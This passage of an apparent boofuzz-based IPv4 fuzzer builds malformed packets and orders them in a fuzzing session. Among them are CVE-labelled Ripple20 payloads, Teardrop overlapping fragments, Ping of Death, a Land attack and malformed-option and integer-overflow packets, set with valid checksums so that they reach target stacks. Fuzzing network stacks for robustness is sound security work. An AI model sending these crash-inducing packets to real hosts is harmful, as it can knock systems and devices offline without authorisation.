                    "Fragment_Data",
                    children=(SmartBytes("Data", b"MISALIGNED_13", size=13, fuzzable=True),),
                ),
            ),
        )

        # Lone tail fragment: MF=0 with a large non-zero fragment offset and no
        # preceding first fragment. Targets reassembly with a missing head.
        ipv4_lone_tail_fragment = Request(
            "IPv4_Lone_Tail_Fragment",
            children=(
                eth(),
                Block(
                    "IP_Header",
                    children=(
                        Byte("Version_IHL", 0x45, fuzzable=False),
                        Byte("TOS", tos, fuzzable=False),
                        Word("Total_Length", 28, endian=">", fuzzable=False),
                        Word("Identification", identification + 720, endian=">", fuzzable=False),
                        # MF=0, large non-zero fragment offset 0x00B9 (byte 1480), no head
                        Word("Flags_FragOffset", 0x00B9, endian=">", fuzzable=False),
                        Byte("TTL", ttl, fuzzable=False),
                        Byte("Protocol", protocol, fuzzable=False),
                        Checksum(
                            "Checksum",
                            block_name="IP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=False
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=False),
                    ),
                ),
                Block(
                    "Fragment_Data",
                    children=(SmartBytes("Data", b"LONETAIL", size=8, fuzzable=True),),
                ),
            ),
        )

        # Corrupted Checksum Test - tests checksum validation logic
        ipv4_corrupted_checksum = Request(
            "IPv4_Corrupted_Checksum",
            children=(
                eth(),
                Block(
                    "IP_Header_BadChecksum",
                    children=(
                        Byte("Version_IHL", 0x45, fuzzable=False),
                        Byte("TOS", tos, fuzzable=False),
                        Word("Total_Length", 20, endian=">", fuzzable=False),
                        Word("Identification", identification + 500, endian=">", fuzzable=False),
                        Word("Flags_FragOffset", 0x4000, endian=">", fuzzable=False),
                        Byte("TTL", ttl, fuzzable=False),
                        Byte("Protocol", protocol, fuzzable=False),
                        # Intentionally corrupted checksums to test validation
                        Group(
                            "Bad_Checksum",
                            values=self._all_values(
                                [
                                    b"\x00\x00",  # Zero checksum
                                    b"\xff\xff",  # All ones
                                    b"\x12\x34",  # Random wrong value
                                    b"\xab\xcd",  # Another wrong value
                                ]
                            ),
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=False
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=False),
                    ),
                ),
                Block(
                    "Payload",
                    children=(
                        SmartString("Data", "corrupted-checksum-test", max_len=100, fuzzable=False),
                    ),
                ),
            ),
        )

        # Incorrect Length Test - tests length field validation logic
        ipv4_incorrect_length = Request(
            "IPv4_Incorrect_Length",
            children=(
                eth(),
                Block(
                    "IP_Header_BadLength",
                    children=(
                        Byte("Version_IHL", 0x45, fuzzable=False),
                        Byte("TOS", tos, fuzzable=False),
                        # Intentionally incorrect length values to test parser validation
                        Group(
                            "Bad_Length",
                            values=self._all_values(
                                [
                                    b"\x00\x10",  # 16 bytes (less than minimum 20)
                                    b"\x00\x14",  # 20 bytes (header only, but we have payload)
                                    b"\xff\xff",  # 65535 bytes (maximum value, way too large)
                                    b"\x00\x00",  # 0 bytes (invalid)
                                    b"\x00\x0a",  # 10 bytes (way too small)
                                ]
                            ),
                        ),
                        Word("Identification", identification + 600, endian=">", fuzzable=False),
                        Word("Flags_FragOffset", 0x4000, endian=">", fuzzable=False),
                        Byte("TTL", ttl, fuzzable=False),
                        Byte("Protocol", protocol, fuzzable=False),
                        Checksum(
                            "Checksum",
                            block_name="IP_Header_BadLength",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=False
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=False),
                    ),
                ),
                Block(
                    "Payload",
                    children=(
                        SmartString("Data", "incorrect-length-test", max_len=100, fuzzable=False),
                    ),
                ),
            ),
        )

        # Ripple20 CVE attacks (Treck TCP/IP Stack vulnerabilities)
        # CVE-2020-11896: Length inconsistency in IPv4/UDP
        # CVE-2020-11900: Double free in IPv4 tunneling
        # CVE-2020-11909: Improper validation in IPv4
        ipv4_ripple20_attacks = Request(
            "IPv4_Ripple20_Attacks",
            children=(
                eth(),
                Group(
                    "ripple20_exploits",
                    # Real IP header checksum on every value: a stack drops a
                    # bad one at ip_rcv before any Ripple20 code path runs.
                    values=self._all_values(
                        [
                            self._with_ip_checksum(p)
                            for p in [
                                # CVE-2020-11896: IPv4/UDP length inconsistency
                                # UDP length field doesn't match IP total length
                                self._create_ip_header_bytes(
                                    0x45, 0, 28, 0xABCD, 0x4000, 64, 17, source_ip, dest_ip
                                )
                                + struct.pack(
                                    ">HHHH", 53, 53, 100, 0
                                ),  # UDP length=100 but IP says 28
                                # CVE-2020-11896 variant: Truncated UDP in fragment
                                self._create_ip_header_bytes(
                                    0x45, 0, 24, 0xABCE, 0x2000, 64, 17, source_ip, dest_ip
                                )
                                + struct.pack(">HH", 53, 53),  # Incomplete UDP header in fragment
                                # CVE-2020-11900: IPv4-in-IPv4 tunneling double free trigger
                                # Encapsulated packet with malformed inner header
                                self._create_ip_header_bytes(
                                    0x45, 0, 48, 0xDEAD, 0x4000, 64, 4, source_ip, dest_ip
                                )
                                + self._create_ip_header_bytes(
                                    0x45, 0, 10, 0xBEEF, 0x4000, 64, 6, source_ip, dest_ip
                                )
                                + b"INNER_DATA",
                                # CVE-2020-11900 variant: Nested fragments
                                self._create_ip_header_bytes(
                                    0x45, 0, 48, 0xDEAE, 0x2000, 64, 4, source_ip, dest_ip
                                )
                                + self._create_ip_header_bytes(
                                    0x45, 0, 28, 0xDEAF, 0x2001, 64, 17, source_ip, dest_ip
                                )
                                + b"NESTED",
                                # CVE-2020-11909: Improper IP validation - negative payload
                                self._create_ip_header_bytes(
                                    0x45, 0, 19, 0xF00D, 0x4000, 64, 6, source_ip, dest_ip
                                ),
                                # CVE-2020-11909 variant: IHL > total length
                                self._create_ip_header_bytes(
                                    0x4F, 0, 40, 0xF00E, 0x4000, 64, 6, source_ip, dest_ip
                                )
                                + b"X" * 20,
                                # Additional Ripple20-style: ICMP with embedded malformed IP.
                                # Patched with a real ICMP checksum: 0 is invalid for a
                                # non-empty ICMP message and is dropped by icmp_rcv before
                                # the embedded IP header is ever parsed.
                                self._with_icmp_checksum(
                                    self._create_ip_header_bytes(
                                        0x45, 0, 56, 0xCCCC, 0x4000, 64, 1, source_ip, dest_ip
                                    )
                                    + struct.pack(
                                        ">BBHBBHHH", 3, 4, 0, 0, 0, 0, 0, 0
                                    )  # ICMP Destination Unreachable
                                    + self._create_ip_header_bytes(
                                        0x45, 0, 10, 0xDDDD, 0x4000, 64, 6, source_ip, dest_ip
                                    )
                                ),
                                # IPnet-style: Malformed GRE tunnel (CVE-2019-12256 pattern)
                                self._create_ip_header_bytes(
                                    0x46, 0, 32, 0xEEEE, 0x4000, 64, 47, source_ip, dest_ip
                                )
                                + b"\x83\xff\x00\x00"  # Malformed IP option
                                + struct.pack(">HH", 0, 0x0800),  # GRE header
                            ]
                        ]
                    ),
                ),
            ),
        )

        # Teardrop attack - overlapping fragments (CVE-1999-0015). These must
        # reach the target as a connected pair: a boofuzz Group sends only
        # one of its values per test case, so the overlap was never actually
        # delivered alongside the first fragment. Kept as their own requests,
        # chained below, instead.
        #
        # Each request's payload is a Group wrapped in _all_values rather than
        # a Static: a Request whose only content is Static has zero fuzzable
        # primitives, so boofuzz's own mutation generator (num_mutations()==0)
        # never produces a test case for it and the exploit is never sent at
        # all. _all_values keeps that single value (the exact Teardrop fill
        # bytes) as the one mutation so the packet goes out unchanged.
        #
        # Fragment 1: offset 0, length 40 (covers bytes [0, 40))
        ipv4_teardrop_first = Request(
            "IPv4_Teardrop_First",
            children=(
                eth(),
                Static(
                    "IP_Header",
                    self._with_ip_checksum(
                        struct.pack(
                            ">BBHHHBBH4s4s",
                            0x45,
                            0,
                            60,
                            0x1111,
                            0x2000,
                            64,
                            17,
                            0,
                            self._ip_to_bytes(source_ip),
                            self._ip_to_bytes(dest_ip),
                        )
                    ),
                ),
                Group("Payload", values=self._all_values([b"A" * 40])),
            ),
        )
        # Fragment 2: offset 24, length 20 (covers bytes [24, 44)) - overlaps
        # fragment 1's [0, 40) range, matching the Teardrop pattern of a
        # second fragment reassembled over data the first already supplied.
        ipv4_teardrop_overlap = Request(
            "IPv4_Teardrop_Overlap",
            children=(
                eth(),
                Static(
                    "IP_Header",
                    self._with_ip_checksum(
                        struct.pack(
                            ">BBHHHBBH4s4s",
                            0x45,
                            0,
                            40,
                            0x1111,
                            0x0003,
                            64,
                            17,
                            0,
                            self._ip_to_bytes(source_ip),
                            self._ip_to_bytes(dest_ip),
                        )
                    ),
                ),
                Group("Payload", values=self._all_values([b"B" * 20])),
            ),
        )

        # Fragment-based vulnerability exploits
        ipv4_fragment_exploits = Request(
            "IPv4_Fragment_Exploits",
            children=(
                eth(),
                Group(
                    "fragment_attacks",
                    # Real IP header checksum on every value: a stack drops a
                    # bad one at ip_rcv before any of these fragment paths run.
                    values=self._all_values(
                        [
                            self._with_ip_checksum(p)
                            for p in [
                                # Ping of Death - Fragment with max offset + 8 bytes data (CVE-1999-0128)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    28,
                                    0x1234,
                                    0x3FFF,
                                    64,
                                    1,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"PINGDEATH",
                                # Fragment exceeding 65535 bytes when reassembled
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    1500,
                                    0x2222,
                                    0x3FF8,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"X" * 1480,
                                # Zero-length fragment edge case
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    20,
                                    0x6666,
                                    0x2000,
                                    64,
                                    1,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                ),
                                # Fragment with reserved flag set (RFC violation)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    100,
                                    0x7777,
                                    0x8000,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"reserved_flag",
                                # Minimum MTU fragment (68 bytes) exploitation
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    68,
                                    0x8888,
                                    0x2000,
                                    64,
                                    17,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"A" * 48,
                                # Fragment with offset at exact boundary (8188*8 = 65504)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    51,
                                    0x9999,
                                    0x1FFC,
                                    64,
                                    1,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"boundary" * 4,
                            ]
                        ]
                    ),
                ),
            ),
        )

        # IPv4 Option Processing Exploits
        ipv4_option_exploits = Request(
            "IPv4_Option_Exploits",
            children=(
                eth(),
                Group(
                    "option_attacks",
                    # Real IP header checksum on every value: a stack drops a
                    # bad one at ip_rcv before option parsing is ever reached.
                    values=self._all_values(
                        [
                            self._with_ip_checksum(p)
                            for p in [
                                # Excessive options causing 60-byte header (max allowed)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x4F,
                                    0,
                                    80,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"\x94\x04\x00\x00" * 15,  # 15 timestamp options (60 bytes)
                                # Malformed loose source route with invalid length
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x46,
                                    0,
                                    28,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"\x83\xff\x00\x00",  # Option 131 with length 255 (invalid)
                                # Record route option pointing beyond header
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x48,
                                    0,
                                    52,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"\x07\x27\xff"
                                + b"\x00" * 32,  # Record route with invalid pointer
                                # Router Alert option with malformed data
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x46,
                                    0,
                                    28,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"\x94\x04\xff\xff",  # Router Alert with non-zero value
                                # Security option with invalid compartments (RFC 1038)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x47,
                                    0,
                                    32,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"\x82\x0b\x00\x00\xff\xff\xff\xff\xff\xff\xff",  # Invalid security level
                                # Stream ID option (deprecated, should be ignored)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x46,
                                    0,
                                    28,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"\x88\x04\xff\xff",  # Stream ID with max value
                            ]
                        ]
                    ),
                ),
            ),
        )

        # Integer overflow and edge case exploits
        ipv4_integer_exploits = Request(
            "IPv4_Integer_Exploits",
            children=(
                eth(),
                Group(
                    "integer_attacks",
                    # Real IP header checksum on every value: a stack drops a
                    # bad one at ip_rcv before integer-edge handling runs.
                    values=self._all_values(
                        [
                            self._with_ip_checksum(p)
                            for p in [
                                # Total length smaller than header (underflow)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    10,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                ),
                                # Total length exactly 20 (minimum, no payload)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    20,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                ),
                                # Maximum total length (65535)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    65535,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"X" * 65515,
                                # IHL indicating header larger than total length
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x4F,
                                    0,
                                    50,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"\x00" * 30,
                                # Fragment offset causing integer overflow (8191*8 + data > 65535)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    100,
                                    0xFFFF,
                                    0x1FFF,
                                    64,
                                    1,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"overflow" * 10,
                                # TTL transitions (255->0, trigger ICMP Time Exceeded)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    84,
                                    0,
                                    0,
                                    1,
                                    6,
                                    0,
                                    self._ip_to_bytes(source_ip),
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"ttl_test" * 8,
                            ]
                        ]
                    ),
                ),
            ),
        )

        # State confusion attacks
        ipv4_state_attacks = Request(
            "IPv4_State_Attacks",
            children=(
                eth(),
                Group(
                    "state_confusion",
                    # Real IP header checksum on every value: a stack drops a
                    # bad one at ip_rcv before state-confusion logic runs.
                    values=self._all_values(
                        [
                            self._with_ip_checksum(p)
                            for p in [
                                # Self-targeting packet (Land attack variant). Patched
                                # with a real TCP checksum: 0 is never legal for TCP and
                                # tcp_v4_rcv drops it before the Land state is reached.
                                self._with_tcp_checksum(
                                    struct.pack(
                                        ">BBHHHBBH4s4s",
                                        0x45,
                                        0,
                                        40,
                                        0x1337,
                                        0x4000,
                                        64,
                                        6,
                                        0,
                                        self._ip_to_bytes(dest_ip),
                                        self._ip_to_bytes(dest_ip),
                                    )
                                    + struct.pack(
                                        ">HHIIBBHHH",
                                        139,
                                        139,
                                        0x12345678,
                                        0x12345678,
                                        0x50,
                                        0x02,
                                        8192,
                                        0,
                                        0,
                                    ),
                                    dest_ip,
                                    dest_ip,
                                ),
                                # Broadcast source/destination confusion
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    28,
                                    0,
                                    0,
                                    64,
                                    17,
                                    0,
                                    b"\xff\xff\xff\xff",
                                    b"\xff\xff\xff\xff",
                                )
                                + struct.pack(">HHHH", 68, 67, 8, 0),  # DHCP ports
                                # Loopback routing confusion. Patched with a real ICMP
                                # checksum: 0 is invalid for a non-empty ICMP message
                                # and is dropped by icmp_rcv before routing is reached.
                                self._with_icmp_checksum(
                                    struct.pack(
                                        ">BBHHHBBH4s4s",
                                        0x45,
                                        0,
                                        84,
                                        0,
                                        0,
                                        64,
                                        1,
                                        0,
                                        b"\x7f\x00\x00\x01",
                                        self._ip_to_bytes(dest_ip),
                                    )
                                    + b"\x08\x00\x00\x00\x00\x01\x00\x01"
                                    + b"loopback_test" * 4
                                ),
                                # Class E address usage (240.0.0.0/4)
                                struct.pack(
                                    ">BBHHHBBH4s4s",
                                    0x45,
                                    0,
                                    60,
                                    0,
                                    0,
                                    64,
                                    6,
                                    0,
                                    b"\xf0\x00\x00\x01",
                                    self._ip_to_bytes(dest_ip),
                                )
                                + b"class_e_test" * 3,
                            ]
                        ]
                    ),
                ),
            ),
        )

        # ==================== SESSION CONNECTION ORDER ====================
        # Optimized for maximum early coverage and crash detection
        # Total estimated time: ~10 minutes for full fuzzing run
        #
        # Use --enable or --disable CLI flags to select specific request groups

        # On IP_HDRINCL (include_ethernet=false) Linux overwrites Total Length
        # and Checksum and rejects IHL < 5 with EINVAL, so these requests would
        # run without testing anything. Skip them there, and say so.
        needs_frame = {"IPv4_Corrupted_Checksum", "IPv4_Incorrect_Length", "IPv4_IHL_Underflow"}
        if not include_ethernet:
            dropped = sorted(n for n in needs_frame if self.is_request_enabled(n))
            if dropped:
                self.log.warning(
                    f"include_ethernet=false: skipping {', '.join(dropped)} (the kernel "
                    "rewrites Total Length/Checksum and rejects IHL < 5 on raw IP sockets)"
                )

        def wanted(name):
            return self.is_request_enabled(name) and (include_ethernet or name not in needs_frame)

        # ==================== PHASE 1: QUICK COVERAGE (~30 sec) ====================
        # Touch all packet types once with minimal params for breadth coverage
        if self.is_request_enabled("IPv4_Quick_Coverage"):
            self.session.connect(ipv4_quick_coverage)

        # ==================== PHASE 2: HIGH-CRASH CVE EXPLOITS (~3 min) ====================
        # Critical CVE attacks that historically cause crashes/RCE
        if self.is_request_enabled("IPv4_Fragment_Exploits"):
            self.session.connect(ipv4_fragment_exploits)  # CVE-1999-0128

        # Teardrop (CVE-1999-0015): chained so the overlap is sent right
        # after the first fragment within the same test case, not as an
        # unrelated standalone packet.
        if self.is_request_enabled("IPv4_Teardrop_First"):
            self.session.connect(ipv4_teardrop_first)
            if self.is_request_enabled("IPv4_Teardrop_Overlap"):
                self.session.connect(ipv4_teardrop_first, ipv4_teardrop_overlap)
        elif self.is_request_enabled("IPv4_Teardrop_Overlap"):
            self.session.connect(ipv4_teardrop_overlap)

        if self.is_request_enabled("IPv4_Option_Exploits"):
            self.session.connect(ipv4_option_exploits)  # CVE-2019-12256 pattern

        if self.is_request_enabled("IPv4_Integer_Exploits"):
            self.session.connect(ipv4_integer_exploits)  # Integer overflow/underflow

        # ==================== PHASE 3: RIPPLE20 & STATE ATTACKS (~2 min) ====================
        # Treck TCP/IP stack CVEs and state confusion attacks
        if self.is_request_enabled("IPv4_Ripple20_Attacks"):
            self.session.connect(ipv4_ripple20_attacks)  # CVE-2020-11896/11900/11909

        if self.is_request_enabled("IPv4_State_Attacks"):
            self.session.connect(ipv4_state_attacks)  # Land attack, broadcast, loopback

        # ==================== PHASE 4: BOUNDARY ATTACKS (~2 min) ====================
        # Validation bypass and boundary testing
        if wanted("IPv4_Corrupted_Checksum"):
            self.session.connect(ipv4_corrupted_checksum)

        if wanted("IPv4_Incorrect_Length"):
            self.session.connect(ipv4_incorrect_length)

        if self.is_request_enabled("IPv4_Malformed"):
            self.session.connect(ipv4_malformed)

        if wanted("IPv4_IHL_Underflow"):
            self.session.connect(ipv4_ihl_underflow)  # IHL < 5 header underflow

        if self.is_request_enabled("IPv4_Fragment_MF_Misaligned"):
            self.session.connect(ipv4_fragment_mf_misaligned)  # MF=1, non-8-aligned

        if self.is_request_enabled("IPv4_Lone_Tail_Fragment"):
            self.session.connect(ipv4_lone_tail_fragment)  # MF=0, missing head

        # ==================== PHASE 5: STANDARD PACKET TYPES (~2 min) ====================
        # Basic protocol fuzzing for full coverage
        if self.is_request_enabled("IPv4_Basic"):
            self.session.connect(ipv4_basic)

        if self.is_request_enabled("IPv4_TCP"):
            self.session.connect(ipv4_tcp)

        if self.is_request_enabled("IPv4_UDP"):
            self.session.connect(ipv4_udp)

        if self.is_request_enabled("IPv4_ICMP"):
            self.session.connect(ipv4_icmp)

        # ==================== PHASE 6: EXTENDED TESTS (conditional) ====================
        # Only enabled with specific options
        if include_options and self.is_request_enabled("IPv4_With_Options"):
            self.session.connect(ipv4_with_options)

        if fragment:
            if self.is_request_enabled("IPv4_Fragment_First"):
                self.session.connect(ipv4_fragment_1)
            if self.is_request_enabled("IPv4_Fragment_Middle"):
                self.session.connect(ipv4_fragment_2)
            if self.is_request_enabled("IPv4_Fragment_Last"):
                self.session.connect(ipv4_fragment_3)
